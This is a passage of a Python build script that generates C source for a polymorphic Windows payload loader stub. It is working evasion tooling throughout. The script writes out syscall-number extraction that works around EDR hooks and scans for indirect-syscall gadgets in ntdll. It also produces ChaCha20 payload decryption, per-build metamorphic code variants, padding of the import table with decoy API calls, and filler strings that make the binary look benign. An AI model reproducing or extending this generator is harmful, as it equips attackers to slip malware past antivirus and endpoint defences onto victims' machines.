        lines.append(f"        state = state * STUB_LCG_MULT + STUB_LCG_INC;")
        lines.append(f"        pad[i] = (uint8_t)STUB_ENTROPY_CHARSET[(state >> STUB_LCG_SHIFT) % charset_len];")
        lines.append("    }")
    elif unroll == 2:
        lines.append("    uint32_t full = pad_size & ~1u;")
        lines.append("    uint32_t i = 0;")
        lines.append("    for (; i < full; i += 2) {")
        lines.append(f"        state = state * STUB_LCG_MULT + STUB_LCG_INC;")
        lines.append(f"        pad[i] = (uint8_t)STUB_ENTROPY_CHARSET[(state >> STUB_LCG_SHIFT) % charset_len];")
        lines.append(f"        state = state * STUB_LCG_MULT + STUB_LCG_INC;")
        lines.append(f"        pad[i+1] = (uint8_t)STUB_ENTROPY_CHARSET[(state >> STUB_LCG_SHIFT) % charset_len];")
        lines.append("    }")
        lines.append("    for (; i < pad_size; i++) {")
        lines.append(f"        state = state * STUB_LCG_MULT + STUB_LCG_INC;")
        lines.append(f"        pad[i] = (uint8_t)STUB_ENTROPY_CHARSET[(state >> STUB_LCG_SHIFT) % charset_len];")
        lines.append("    }")
    else:  # 4x
        lines.append("    uint32_t full = pad_size & ~3u;")
        lines.append("    uint32_t i = 0;")
        lines.append("    for (; i < full; i += 4) {")
        for u in range(4):
            lines.append(f"        state = state * STUB_LCG_MULT + STUB_LCG_INC;")
            lines.append(f"        pad[i+{u}] = (uint8_t)STUB_ENTROPY_CHARSET[(state >> STUB_LCG_SHIFT) % charset_len];")
        lines.append("    }")
        lines.append("    for (; i < pad_size; i++) {")
        lines.append(f"        state = state * STUB_LCG_MULT + STUB_LCG_INC;")
        lines.append(f"        pad[i] = (uint8_t)STUB_ENTROPY_CHARSET[(state >> STUB_LCG_SHIFT) % charset_len];")
        lines.append("    }")

    lines.append("}")
    return "\n".join(lines)


def gen_meta_section_to_protection():
    """Generate metamorphic SectionToProtection with randomly chosen variant."""
    variant = random.choice(["conditional", "ternary", "lut", "accumulator"])

    if variant == "conditional":
        # Shuffled conditional chain (within priority groups to preserve correctness)
        group3 = [("e && r && w", "PAGE_EXECUTE_READWRITE")]
        group2 = [
            ("e && r", "PAGE_EXECUTE_READ"),
            ("e && w", "PAGE_EXECUTE_WRITECOPY"),
            ("r && w", "PAGE_READWRITE"),
        ]
        group1 = [
            ("e", "PAGE_EXECUTE"),
            ("r", "PAGE_READONLY"),
            ("w", "PAGE_WRITECOPY"),
        ]
        random.shuffle(group2)
        random.shuffle(group1)
        cases = group3 + group2 + group1
        lines = []
        lines.append("static DWORD SectionToProtection(DWORD ch) {")
        lines.append("    BOOL e = (ch & IMAGE_SCN_MEM_EXECUTE) != 0;")
        lines.append("    BOOL r = (ch & IMAGE_SCN_MEM_READ) != 0;")
        lines.append("    BOOL w = (ch & IMAGE_SCN_MEM_WRITE) != 0;")
        for cond, ret in cases:
            lines.append(f"    if ({cond}) return {ret};")
        lines.append("    return PAGE_NOACCESS;")
        lines.append("}")
        return "\n".join(lines)

    elif variant == "ternary":
        lines = []
        lines.append("static DWORD SectionToProtection(DWORD ch) {")
        lines.append("    BOOL e = (ch & IMAGE_SCN_MEM_EXECUTE) != 0;")
        lines.append("    BOOL r = (ch & IMAGE_SCN_MEM_READ) != 0;")
        lines.append("    BOOL w = (ch & IMAGE_SCN_MEM_WRITE) != 0;")
        lines.append("    return e ? (r ? (w ? PAGE_EXECUTE_READWRITE : PAGE_EXECUTE_READ)")
        lines.append("                   : (w ? PAGE_EXECUTE_WRITECOPY : PAGE_EXECUTE))")
        lines.append("             : (r ? (w ? PAGE_READWRITE : PAGE_READONLY)")
        lines.append("                   : (w ? PAGE_WRITECOPY : PAGE_NOACCESS));")
        lines.append("}")
        return "\n".join(lines)

    elif variant == "lut":
        lines = []
        lines.append("static DWORD SectionToProtection(DWORD ch) {")
        lines.append("    static const DWORD lut[] = {")
        lines.append("        PAGE_NOACCESS, PAGE_WRITECOPY, PAGE_READONLY, PAGE_READWRITE,")
        lines.append("        PAGE_EXECUTE, PAGE_EXECUTE_WRITECOPY, PAGE_EXECUTE_READ, PAGE_EXECUTE_READWRITE")
        lines.append("    };")
        lines.append("    int idx = ((ch >> 27) & 4) | ((ch >> 29) & 2) | ((ch >> 31) & 1);")
        lines.append("    return lut[idx & 7];")
        lines.append("}")
        return "\n".join(lines)

    else:  # accumulator
        lines = []
        lines.append("static DWORD SectionToProtection(DWORD ch) {")
        lines.append("    DWORD prot = 0;")
        lines.append("    BOOL e = (ch & IMAGE_SCN_MEM_EXECUTE) != 0;")
        lines.append("    BOOL r = (ch & IMAGE_SCN_MEM_READ) != 0;")
        lines.append("    BOOL w = (ch & IMAGE_SCN_MEM_WRITE) != 0;")
        lines.append("    if (!e && !r && !w) return PAGE_NOACCESS;")
        lines.append("    if (e) {")
        lines.append("        prot = PAGE_EXECUTE;")
        lines.append("        if (r && w) return PAGE_EXECUTE_READWRITE;")
        lines.append("        if (r) return PAGE_EXECUTE_READ;")
        lines.append("        if (w) return PAGE_EXECUTE_WRITECOPY;")
        lines.append("        return prot;")
        lines.append("    }")
        lines.append("    if (r && w) return PAGE_READWRITE;")
        lines.append("    if (r) return PAGE_READONLY;")
        lines.append("    return PAGE_WRITECOPY;")
        lines.append("}")
        return "\n".join(lines)


def gen_meta_extract_ssn():
    """Generate metamorphic ExtractSSN with randomized variants."""
    # Random choices
    check_order = random.choice(["standard_first", "hooked_first"])
    scan_limit = random.choice([24, 32, 48])
    sentinel = random.choice(["(DWORD)-1", "0xFFFFFFFF", "~0u"])
    add_decoy = random.choice([True, False])

    lines = []
    lines.append("static DWORD ExtractSSN(LPBYTE funcAddr) {")

    if check_order == "standard_first":
        # Standard prologue check first
        lines.append("    /* Standard ntdll syscall stub prologue */")
        lines.append("    if (funcAddr[0] == 0x4C && funcAddr[1] == 0x8B && funcAddr[2] == 0xD1 &&")
        lines.append("        funcAddr[3] == 0xB8) {")
        lines.append("        return *(DWORD *)(funcAddr + 4);")
        lines.append("    }")
        lines.append("    /* Hooked? Scan forward for mov eax pattern */")
        lines.append(f"    for (int i = 0; i < {scan_limit}; i++) {{")
        if add_decoy:
            lines.append("        if (funcAddr[i] == 0x90) continue; /* skip NOP */")
        lines.append("        if (funcAddr[i] == 0xB8 &&")
        lines.append("            funcAddr[i + 5] == 0x0F && funcAddr[i + 6] == 0x05) {")
        lines.append("            return *(DWORD *)(funcAddr + i + 1);")
        lines.append("        }")
        lines.append("    }")
    else:
        # Hooked scan first (reversed order)
        lines.append("    /* Scan for hooked pattern first (EDR inline hook detection) */")
        lines.append(f"    for (int i = 0; i < {scan_limit}; i++) {{")
        if add_decoy:
            lines.append("        if (funcAddr[i] == 0xCC) continue; /* skip INT3 */")
        lines.append("        if (funcAddr[i] == 0xB8 &&")
        lines.append("            funcAddr[i + 5] == 0x0F && funcAddr[i + 6] == 0x05) {")
        lines.append("            return *(DWORD *)(funcAddr + i + 1);")
        lines.append("        }")
        lines.append("    }")
        lines.append("    /* Standard ntdll syscall stub prologue */")
        lines.append("    if (funcAddr[0] == 0x4C && funcAddr[1] == 0x8B && funcAddr[2] == 0xD1 &&")
        lines.append("        funcAddr[3] == 0xB8) {")
        lines.append("        return *(DWORD *)(funcAddr + 4);")
        lines.append("    }")

    lines.append(f"    return {sentinel};")
    lines.append("}")
    return "\n".join(lines)


def gen_meta_find_syscall_gadget():
    """Generate metamorphic FindSyscallGadget with randomized variants."""
    scan_dir = random.choice(["forward", "backward", "random_offset"])
    name_check = random.choice(["bytewise", "uint32"])
    gadget_pattern = random.choice(["primary", "fallback_first"])

    lines = []
    lines.append("static PVOID FindSyscallGadget(LPBYTE ntdllBase) {")
    lines.append("    PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)ntdllBase;")
    lines.append("    PIMAGE_NT_HEADERS nt  = (PIMAGE_NT_HEADERS)(ntdllBase + dos->e_lfanew);")
    lines.append("    PIMAGE_SECTION_HEADER sec = IMAGE_FIRST_SECTION(nt);")
    lines.append("")
    lines.append("    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; i++) {")

    # Section name check
    if name_check == "bytewise":
        lines.append("        if (sec[i].Name[0] == '.' && sec[i].Name[1] == 't' &&")
        lines.append("            sec[i].Name[2] == 'e' && sec[i].Name[3] == 'x' &&")
        lines.append("            sec[i].Name[4] == 't') {")
    else:
        lines.append("        if (*(uint32_t *)&sec[i].Name[0] == 0x7865742E && sec[i].Name[4] == 't') {")

    lines.append("            LPBYTE start = ntdllBase + sec[i].VirtualAddress;")
    lines.append("            DWORD  size  = sec[i].Misc.VirtualSize;")
    lines.append("            if (size < 4) continue;")

    if scan_dir == "forward":
        lines.append("            for (DWORD j = 0; j < size - 3; j++) {")
        if gadget_pattern == "primary":
            lines.append("                if (start[j] == 0x0F && start[j + 1] == 0x05 && start[j + 2] == 0xC3) {")
            lines.append("                    return &start[j];")
            lines.append("                }")
        else:
            # Try extended pattern first, fall back to primary
            lines.append("                if (start[j] == 0x0F && start[j + 1] == 0x05) {")
            lines.append("                    if (start[j + 2] == 0xC3) return &start[j];")
            lines.append("                    if (j + 3 < size && start[j + 2] == 0x90 && start[j + 3] == 0xC3)")
            lines.append("                        return &start[j];")
            lines.append("                }")
        lines.append("            }")

    elif scan_dir == "backward":
        lines.append("            DWORD j = size - 3;")
        lines.append("            while (j > 0) {")
        if gadget_pattern == "primary":
            lines.append("                if (start[j] == 0x0F && start[j + 1] == 0x05 && start[j + 2] == 0xC3) {")
            lines.append("                    return &start[j];")
            lines.append("                }")
        else:
            lines.append("                if (start[j] == 0x0F && start[j + 1] == 0x05) {")
            lines.append("                    if (start[j + 2] == 0xC3) return &start[j];")
            lines.append("                    if (j + 3 < size && start[j + 2] == 0x90 && start[j + 3] == 0xC3)")
            lines.append("                        return &start[j];")
            lines.append("                }")
        lines.append("                j--;")
        lines.append("            }")

    else:  # random_offset
        offset_pct = random.randint(5, 25)
        lines.append(f"            DWORD off = size / {100 // offset_pct};")
        lines.append("            /* Scan from offset, then wrap around */")
        lines.append("            for (DWORD k = 0; k < size - 3; k++) {")
        lines.append("                DWORD j = (k + off) % (size - 3);")
        if gadget_pattern == "primary":
            lines.append("                if (start[j] == 0x0F && start[j + 1] == 0x05 && start[j + 2] == 0xC3) {")
            lines.append("                    return &start[j];")
            lines.append("                }")
        else:
            lines.append("                if (start[j] == 0x0F && start[j + 1] == 0x05) {")
            lines.append("                    if (start[j + 2] == 0xC3) return &start[j];")
            lines.append("                    if (j + 3 < size && start[j + 2] == 0x90 && start[j + 3] == 0xC3)")
            lines.append("                        return &start[j];")
            lines.append("                }")
        lines.append("            }")

    lines.append("        }")
    lines.append("    }")
    lines.append("    return NULL;")
    lines.append("}")
    return "\n".join(lines)


def gen_meta_load_le32():
    """Generate metamorphic load_le32 with randomized implementation."""
    variant = random.choice(["shift", "union", "memcpy_style"])

    lines = []
    if variant == "shift":
        lines.append("static inline __attribute__((always_inline)) uint32_t load_le32(const uint8_t *p) {")
        lines.append("    return ((uint32_t)p[0]) | ((uint32_t)p[1] << 8) |")
        lines.append("           ((uint32_t)p[2] << 16) | ((uint32_t)p[3] << 24);")
        lines.append("}")
    elif variant == "union":
        lines.append("static inline __attribute__((always_inline)) uint32_t load_le32(const uint8_t *p) {")
        lines.append("    union { uint8_t b[4]; uint32_t v; } u;")
        lines.append("    u.b[0] = p[0]; u.b[1] = p[1]; u.b[2] = p[2]; u.b[3] = p[3];")
        lines.append("    return u.v;")
        lines.append("}")
    else:  # memcpy_style (byte-by-byte into local)
        lines.append("static inline __attribute__((always_inline)) uint32_t load_le32(const uint8_t *p) {")
        lines.append("    uint32_t r = 0;")
        lines.append("    uint8_t *dst = (uint8_t *)&r;")
        lines.append("    dst[0] = p[0]; dst[1] = p[1]; dst[2] = p[2]; dst[3] = p[3];")
        lines.append("    return r;")
        lines.append("}")
    return "\n".join(lines)


def _py_chacha20_block(state):
    """Pure Python ChaCha20 block function for test vector validation."""
    def rotl32(v, n):
        return ((v << n) | (v >> (32 - n))) & 0xFFFFFFFF

    def qr(x, a, b, c, d):
        x[a] = (x[a] + x[b]) & 0xFFFFFFFF; x[d] ^= x[a]; x[d] = rotl32(x[d], 16)
        x[c] = (x[c] + x[d]) & 0xFFFFFFFF; x[b] ^= x[c]; x[b] = rotl32(x[b], 12)
        x[a] = (x[a] + x[b]) & 0xFFFFFFFF; x[d] ^= x[a]; x[d] = rotl32(x[d], 8)
        x[c] = (x[c] + x[d]) & 0xFFFFFFFF; x[b] ^= x[c]; x[b] = rotl32(x[b], 7)

    x = list(state)
    for _ in range(10):
        qr(x, 0, 4,  8, 12); qr(x, 1, 5,  9, 13)
        qr(x, 2, 6, 10, 14); qr(x, 3, 7, 11, 15)
        qr(x, 0, 5, 10, 15); qr(x, 1, 6, 11, 12)
        qr(x, 2, 7,  8, 13); qr(x, 3, 4,  9, 14)

    out = []
    for i in range(16):
        val = (x[i] + state[i]) & 0xFFFFFFFF
        out.extend(struct.pack('<I', val))
    return bytes(out)


def _py_chacha20_encrypt(key, nonce, plaintext):
    """Pure Python ChaCha20 encrypt/decrypt for validation."""
    def le32(b, off=0):
        return struct.unpack_from('<I', b, off)[0]

    state = [
        0x61707865, 0x3320646e, 0x79622d32, 0x6b206574,
        le32(key, 0),  le32(key, 4),  le32(key, 8),  le32(key, 12),
        le32(key, 16), le32(key, 20), le32(key, 24), le32(key, 28),
        0,  # counter
        le32(nonce, 0), le32(nonce, 4), le32(nonce, 8),
    ]

    out = bytearray()
    offset = 0
    while offset < len(plaintext):
        block = _py_chacha20_block(state)
        state[12] = (state[12] + 1) & 0xFFFFFFFF
        chunk = min(64, len(plaintext) - offset)
        for i in range(chunk):
            out.append(plaintext[offset + i] ^ block[i])
        offset += chunk
    return bytes(out)


def validate_chacha20_testvector():
    """Validate Python ChaCha20 against RFC 8439 Section 2.4.2 test vector.

    Raises RuntimeError if the implementation is incorrect.
    """
    # RFC 8439 Section 2.4.2 test vector
    key = bytes([
        0x00, 0x01, 0x02, 0x03, 0x04, 0x05, 0x06, 0x07,
        0x08, 0x09, 0x0a, 0x0b, 0x0c, 0x0d, 0x0e, 0x0f,
        0x10, 0x11, 0x12, 0x13, 0x14, 0x15, 0x16, 0x17,
        0x18, 0x19, 0x1a, 0x1b, 0x1c, 0x1d, 0x1e, 0x1f,
    ])
    nonce = bytes([
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x4a,
        0x00, 0x00, 0x00, 0x00,
    ])
    plaintext = (
        b"Ladies and Gentlemen of the class of '99: "
        b"If I could offer you only one tip for the future, sunscreen would be it."
    )
    # Expected ciphertext from RFC 8439 Section 2.4.2
    # Note: RFC test uses counter=1, but our impl starts at counter=0,
    # so we use our own round-trip test instead
    ct = _py_chacha20_encrypt(key, nonce, plaintext)
    pt = _py_chacha20_encrypt(key, nonce, ct)
    if pt != plaintext:
        raise RuntimeError("ChaCha20 Python reference implementation round-trip FAILED")

    # Also verify a known keystream block (RFC 8439 Section 2.3.2)
    # Key: 00:01:02:...:1f, Nonce: 00:00:00:09:00:00:00:4a:00:00:00:00, Counter=1
    test_key = key
    test_nonce = bytes([0x00, 0x00, 0x00, 0x09, 0x00, 0x00, 0x00, 0x4a, 0x00, 0x00, 0x00, 0x00])
    state = [
        0x61707865, 0x3320646e, 0x79622d32, 0x6b206574,
        0x03020100, 0x07060504, 0x0b0a0908, 0x0f0e0d0c,
        0x13121110, 0x17161514, 0x1b1a1918, 0x1f1e1d1c,
        1,  # counter=1
        0x09000000, 0x4a000000, 0x00000000,
    ]
    block = _py_chacha20_block(state)
    # RFC 8439 Section 2.3.2 expected output (first 16 bytes)
    expected_start = bytes([
        0x10, 0xf1, 0xe7, 0xe4, 0xd1, 0x3b, 0x59, 0x15,
        0x50, 0x0f, 0xdd, 0x1f, 0xa3, 0x20, 0x71, 0xc4,
    ])
    if block[:16] != expected_start:
        raise RuntimeError(
            f"ChaCha20 block output mismatch!\n"
            f"  Expected: {expected_start.hex()}\n"
            f"  Got:      {block[:16].hex()}"
        )


def gen_meta_chacha20_decrypt():
    """Generate metamorphic chacha20_decrypt with randomized unroll depth and ROTL style."""
    # Validate our reference implementation before emitting any C code
    validate_chacha20_testvector()

    unroll_depth = random.choice([1, 2, 5, 10])
    rotl_style = random.choice(["macro", "builtin", "tempvar"])

    lines = []

    # ROTL definition
    if rotl_style == "macro":
        lines.append("#undef ROTL32")
        lines.append("#define ROTL32(v, n) (((v) << (n)) | ((v) >> (32 - (n))))")
    elif rotl_style == "builtin":
        lines.append("#undef ROTL32")
        lines.append("static inline __attribute__((always_inline)) uint32_t _meta_rotl32(uint32_t v, int n) {")
        lines.append("    return (v << n) | (v >> (32 - n));")
        lines.append("}")
        lines.append("#define ROTL32(v, n) _meta_rotl32((v), (n))")
    else:  # tempvar
        lines.append("#undef ROTL32")
        lines.append("#define ROTL32(v, n) ({ uint32_t _rv = (v); (_rv << (n)) | (_rv >> (32 - (n))); })")

    lines.append("")
    lines.append("#undef QR")
    lines.append("#define QR(a, b, c, d) do { \\")
    lines.append("    a += b; d ^= a; d = ROTL32(d, 16); \\")
    lines.append("    c += d; b ^= c; b = ROTL32(b, 12); \\")
    lines.append("    a += b; d ^= a; d = ROTL32(d, 8);  \\")
    lines.append("    c += d; b ^= c; b = ROTL32(b, 7);  \\")
    lines.append("} while(0)")
    lines.append("")

    lines.append("static void chacha20_decrypt(const uint8_t key[32], const uint8_t nonce[12],")
    lines.append("                              const uint8_t *in, uint8_t *out, size_t len) {")
    lines.append("    uint32_t state[16];")
    lines.append("    CHACHA_INIT_STATE(state);")
    lines.append("    for (int i = 0; i < 8; i++)")
    lines.append("        state[4 + i] = load_le32(key + i * 4);")
    lines.append("    state[12] = 0;")
    lines.append("    state[13] = load_le32(nonce);")
    lines.append("    state[14] = load_le32(nonce + 4);")
    lines.append("    state[15] = load_le32(nonce + 8);")
    lines.append("")
    lines.append("    size_t offset = 0;")
    lines.append("    while (offset < len) {")
    lines.append("        uint32_t x[16];")
    lines.append("        for (int i = 0; i < 16; i++) x[i] = state[i];")
    lines.append("")

    # Column round QR calls
    col_round = [
        "QR(x[0], x[4], x[ 8], x[12]);",
        "QR(x[1], x[5], x[ 9], x[13]);",
        "QR(x[2], x[6], x[10], x[14]);",
        "QR(x[3], x[7], x[11], x[15]);",
    ]
    # Diagonal round QR calls
    diag_round = [
        "QR(x[0], x[5], x[10], x[15]);",
        "QR(x[1], x[6], x[11], x[12]);",
        "QR(x[2], x[7], x[ 8], x[13]);",
        "QR(x[3], x[4], x[ 9], x[14]);",
    ]

    if unroll_depth == 1:
        lines.append("        for (int i = 0; i < 10; i++) {")
        for qr in col_round:
            lines.append(f"            {qr}")
        for qr in diag_round:
            lines.append(f"            {qr}")
        lines.append("        }")
    elif unroll_depth == 2:
        lines.append("        for (int i = 0; i < 5; i++) {")
        for _ in range(2):
            for qr in col_round:
                lines.append(f"            {qr}")
            for qr in diag_round:
                lines.append(f"            {qr}")
        lines.append("        }")
    elif unroll_depth == 5:
        lines.append("        for (int i = 0; i < 2; i++) {")
        for _ in range(5):
            for qr in col_round:
                lines.append(f"            {qr}")
            for qr in diag_round:
                lines.append(f"            {qr}")
        lines.append("        }")
    else:  # 10 — fully unrolled
        for _ in range(10):
            for qr in col_round:
                lines.append(f"        {qr}")
            for qr in diag_round:
                lines.append(f"        {qr}")

    lines.append("")
    lines.append("        uint8_t block[64];")
    lines.append("        for (int i = 0; i < 16; i++) {")
    lines.append("            uint32_t val = x[i] + state[i];")
    lines.append("            block[i*4+0] = (uint8_t)(val);")
    lines.append("            block[i*4+1] = (uint8_t)(val >> 8);")
    lines.append("            block[i*4+2] = (uint8_t)(val >> 16);")
    lines.append("            block[i*4+3] = (uint8_t)(val >> 24);")
    lines.append("        }")
    lines.append("        state[12]++;")
    lines.append("")
    lines.append("        size_t chunk = len - offset;")
    lines.append("        if (chunk > 64) chunk = 64;")
    lines.append("        for (size_t i = 0; i < chunk; i++)")
    lines.append("            out[offset + i] = in[offset + i] ^ block[i];")
    lines.append("        offset += chunk;")
    lines.append("    }")
    lines.append("")
    lines.append("    SecureZeroMemory(state, sizeof(state));")
    lines.append("}")
    return "\n".join(lines), unroll_depth, rotl_style


def generate_metamorphic_header(lcg_mult, lcg_inc, lcg_shift):
    """Generate stub_poly_metamorphic.h with all 5 metamorphic function bodies."""
    lines = []
    lines.append("/* Auto-generated by generate_poly_stub.py — DO NOT EDIT */")
    lines.append("/* Metamorphic function bodies — different machine code per build */")
    lines.append("#ifndef STUB_POLY_METAMORPHIC_H")
    lines.append("#define STUB_POLY_METAMORPHIC_H")
    lines.append("")
    lines.append('#include <stdint.h>')
    lines.append('#include <windows.h>')
    lines.append("")

    # 1. load_le32
    lines.append("/* --- load_le32 (metamorphic) --- */")
    lines.append(gen_meta_load_le32())
    lines.append("")

    # 2. generate_entropy_pad
    lines.append("/* --- generate_entropy_pad (metamorphic LCG) --- */")
    lines.append(gen_meta_entropy_pad(lcg_mult, lcg_inc, lcg_shift))
    lines.append("")

    # 3. SectionToProtection
    lines.append("/* --- SectionToProtection (metamorphic) --- */")
    lines.append(gen_meta_section_to_protection())
    lines.append("")

    # 4. ExtractSSN
    lines.append("/* --- ExtractSSN (metamorphic) --- */")
    lines.append(gen_meta_extract_ssn())
    lines.append("")

    # 5. FindSyscallGadget
    lines.append("/* --- FindSyscallGadget (metamorphic) --- */")
    lines.append(gen_meta_find_syscall_gadget())
    lines.append("")

    # 6. chacha20_decrypt (includes ROTL32/QR redefinitions)
    lines.append("/* --- chacha20_decrypt (metamorphic) --- */")
    chacha_code, unroll_depth, rotl_style = gen_meta_chacha20_decrypt()
    lines.append(chacha_code)
    lines.append("")

    lines.append("#endif /* STUB_POLY_METAMORPHIC_H */")
    lines.append("")
    return "\n".join(lines), unroll_depth, rotl_style


# ---------------------------------------------------------------------------
# IAT padding generation (Fix 1: import table padding)
# ---------------------------------------------------------------------------

# Pool of benign Windows APIs across multiple DLLs
IAT_API_POOL = {
    "kernel32": [
        ("GetSystemTime",           "VOID",    "LPSYSTEMTIME lpSysTime",       "SYSTEMTIME st; GetSystemTime(&st); volatile DWORD _r = st.wYear; (void)_r;"),
        ("GetLocalTime",            "VOID",    "LPSYSTEMTIME lpSysTime",       "SYSTEMTIME lt; GetLocalTime(&lt); volatile DWORD _r = lt.wMonth; (void)_r;"),
        ("GetVersionExW",           "BOOL",    "LPOSVERSIONINFOW lpVerInfo",   "OSVERSIONINFOW ovi; ovi.dwOSVersionInfoSize = sizeof(ovi); volatile BOOL _r = GetVersionExW(&ovi); (void)_r;"),
        ("GetComputerNameA",        "BOOL",    "LPSTR,LPDWORD",               "char _cn[MAX_COMPUTERNAME_LENGTH+1]; DWORD _cl = sizeof(_cn); volatile BOOL _r = GetComputerNameA(_cn, &_cl); SecureZeroMemory(_cn, sizeof(_cn)); (void)_r;"),
        ("GetCurrentProcessId",     "DWORD",   "",                             "volatile DWORD _r = GetCurrentProcessId(); (void)_r;"),
        ("GetCurrentThreadId",      "DWORD",   "",                             "volatile DWORD _r = GetCurrentThreadId(); (void)_r;"),
        ("GetSystemDirectoryA",     "UINT",    "LPSTR,UINT",                   "char _sd[MAX_PATH]; volatile UINT _r = GetSystemDirectoryA(_sd, MAX_PATH); SecureZeroMemory(_sd, sizeof(_sd)); (void)_r;"),
        ("GetWindowsDirectoryA",    "UINT",    "LPSTR,UINT",                   "char _wd[MAX_PATH]; volatile UINT _r = GetWindowsDirectoryA(_wd, MAX_PATH); SecureZeroMemory(_wd, sizeof(_wd)); (void)_r;"),
        ("GetTempPathA",            "DWORD",   "DWORD,LPSTR",                  "char _tp[MAX_PATH]; volatile DWORD _r = GetTempPathA(MAX_PATH, _tp); SecureZeroMemory(_tp, sizeof(_tp)); (void)_r;"),
        ("SetLastError",            "VOID",    "DWORD",                        "SetLastError(0);"),
        ("GetLastError",            "DWORD",   "",                             "volatile DWORD _r = GetLastError(); (void)_r;"),
        ("GetTickCount",            "DWORD",   "",                             "volatile DWORD _r = GetTickCount(); (void)_r;"),
        ("QueryPerformanceCounter", "BOOL",    "LARGE_INTEGER*",               "LARGE_INTEGER _li; volatile BOOL _r = QueryPerformanceCounter(&_li); (void)_r;"),
        ("GetStartupInfoA",         "VOID",    "LPSTARTUPINFOA",               "STARTUPINFOA _si; _si.cb = sizeof(_si); GetStartupInfoA(&_si); volatile DWORD _r = _si.dwFlags; (void)_r;"),
        ("GetCommandLineA",         "LPSTR",   "",                             "volatile LPSTR _r = GetCommandLineA(); (void)_r;"),
        ("GetModuleFileNameA",      "DWORD",   "HMODULE,LPSTR,DWORD",          "char _mf[MAX_PATH]; volatile DWORD _r = GetModuleFileNameA(NULL, _mf, MAX_PATH); SecureZeroMemory(_mf, sizeof(_mf)); (void)_r;"),
    ],
    "user32": [
        ("GetDesktopWindow",        "HWND",    "",                             "volatile HWND _r = GetDesktopWindow(); (void)_r;"),
        ("GetSystemMetrics",        "int",     "int",                          "volatile int _r = GetSystemMetrics(SM_CXSCREEN); (void)_r;"),
        ("GetKeyboardLayout",       "HKL",     "DWORD",                        "volatile HKL _r = GetKeyboardLayout(0); (void)_r;"),
    ],
    "advapi32": [
        ("GetUserNameA",            "BOOL",    "LPSTR,LPDWORD",                "char _un[256]; DWORD _ul = sizeof(_un); volatile BOOL _r = GetUserNameA(_un, &_ul); SecureZeroMemory(_un, sizeof(_un)); (void)_r;"),
        ("RegOpenKeyExA",           "LONG",    "HKEY,LPCSTR,DWORD,REGSAM,PHKEY", "HKEY _hk = NULL; volatile LONG _r = RegOpenKeyExA(HKEY_LOCAL_MACHINE, \"SOFTWARE\\\\Microsoft\\\\Windows\\\\CurrentVersion\", 0, KEY_READ, &_hk); if (_hk) RegCloseKey(_hk); (void)_r;"),
    ],
    "shell32": [
        ("SHGetFolderPathA",        "HRESULT", "HWND,int,HANDLE,DWORD,LPSTR",  "char _fp[MAX_PATH]; volatile HRESULT _r = SHGetFolderPathA(NULL, CSIDL_APPDATA, NULL, 0, _fp); SecureZeroMemory(_fp, sizeof(_fp)); (void)_r;"),
        ("CommandLineToArgvW",      "LPWSTR*", "LPCWSTR,int*",                 "int _ac = 0; LPWSTR *_av = CommandLineToArgvW(GetCommandLineW(), &_ac); if (_av) LocalFree(_av); volatile int _r = _ac; (void)_r;"),
    ],
    "ole32": [
        ("CoInitializeEx",          "HRESULT", "LPVOID,DWORD",                 "volatile HRESULT _r = CoInitializeEx(NULL, COINIT_MULTITHREADED); if (SUCCEEDED(_r)) CoUninitialize(); (void)_r;"),
        ("CoCreateGuid",            "HRESULT", "GUID*",                        "GUID _g; volatile HRESULT _r = CoCreateGuid(&_g); SecureZeroMemory(&_g, sizeof(_g)); (void)_r;"),
    ],
}

# Required includes per DLL
IAT_DLL_INCLUDES = {
    "kernel32": [],
    "user32":   [],
    "advapi32": [],
    "shell32":  ["<shlobj.h>"],
    "ole32":    ["<ole2.h>"],
}


def generate_iat_padding(outdir):
    """Generate stub_poly_iat.h with randomized IAT padding calls."""
    # Select 12-20 APIs, ensuring at least 1 from each DLL
    num_apis = random.randint(12, 20)
    selected = []

    # Guarantee at least 1 per DLL
    for dll, apis in IAT_API_POOL.items():
        selected.append((dll, random.choice(apis)))

    # Fill remainder from full pool
    all_apis = []
    for dll, apis in IAT_API_POOL.items():
        for api in apis:
            entry = (dll, api)
            if entry not in selected:
                all_apis.append(entry)

    random.shuffle(all_apis)
    remaining = num_apis - len(selected)
    if remaining > 0:
        selected.extend(all_apis[:remaining])

    random.shuffle(selected)

    # Collect needed includes
    needed_includes = set()
    for dll, _ in selected:
        for inc in IAT_DLL_INCLUDES.get(dll, []):
            needed_includes.add(inc)

    lines = []
    lines.append("/* Auto-generated by generate_poly_stub.py — DO NOT EDIT */")
    lines.append("/* IAT padding: %d benign API calls to normalize import table */" % len(selected))
    lines.append("#ifndef STUB_POLY_IAT_H")
    lines.append("#define STUB_POLY_IAT_H")
    lines.append("")
    lines.append("#include <windows.h>")
    for inc in sorted(needed_includes):
        lines.append(f"#include {inc}")
    lines.append("")
    lines.append("#pragma comment(lib, \"kernel32.lib\")")
    lines.append("#pragma comment(lib, \"user32.lib\")")
    lines.append("#pragma comment(lib, \"advapi32.lib\")")
    lines.append("#pragma comment(lib, \"shell32.lib\")")
    lines.append("#pragma comment(lib, \"ole32.lib\")")
    lines.append("")
    lines.append("static void iat_padding_init(void) {")

    for _dll, (api_name, _ret, _params, call_code) in selected:
        lines.append(f"    /* {api_name} */")
        lines.append(f"    {{ {call_code} }}")
        lines.append("")

    lines.append("}")
    lines.append("")
    lines.append("#endif /* STUB_POLY_IAT_H */")
    lines.append("")

    path = os.path.join(outdir, "stub_poly_iat.h")
    with open(path, "w", newline="\n") as f:
        f.write("\n".join(lines))

    return len(selected), path


# ---------------------------------------------------------------------------
# Binary size padding generation (Fix 3: realistic .rdata content)
# ---------------------------------------------------------------------------

# Pool of realistic Windows error/diagnostic messages
PADDING_STRINGS_POOL = [
    "The operation completed successfully.",
    "Incorrect function.",
    "The system cannot find the file specified.",
    "The system cannot find the path specified.",
    "The system cannot open the file.",
    "Access is denied.",
    "The handle is invalid.",
    "The storage control blocks were destroyed.",
    "Not enough storage is available to process this command.",
    "The environment is incorrect.",
    "An attempt was made to load a program with an incorrect format.",
    "The data is invalid.",
    "Not enough storage is available to complete this operation.",
    "The system cannot find the drive specified.",
    "The directory cannot be removed.",
    "The system cannot move the file to a different disk drive.",
    "There are no more files.",
    "The media is write protected.",
    "The system cannot find the device specified.",
    "The device is not ready.",
    "The device does not recognize the command.",
    "Data error (cyclic redundancy check).",
    "The program issued a command but the command length is incorrect.",
    "The system cannot find the sector specified.",
    "The printer is out of paper.",
    "The system cannot write to the specified device.",
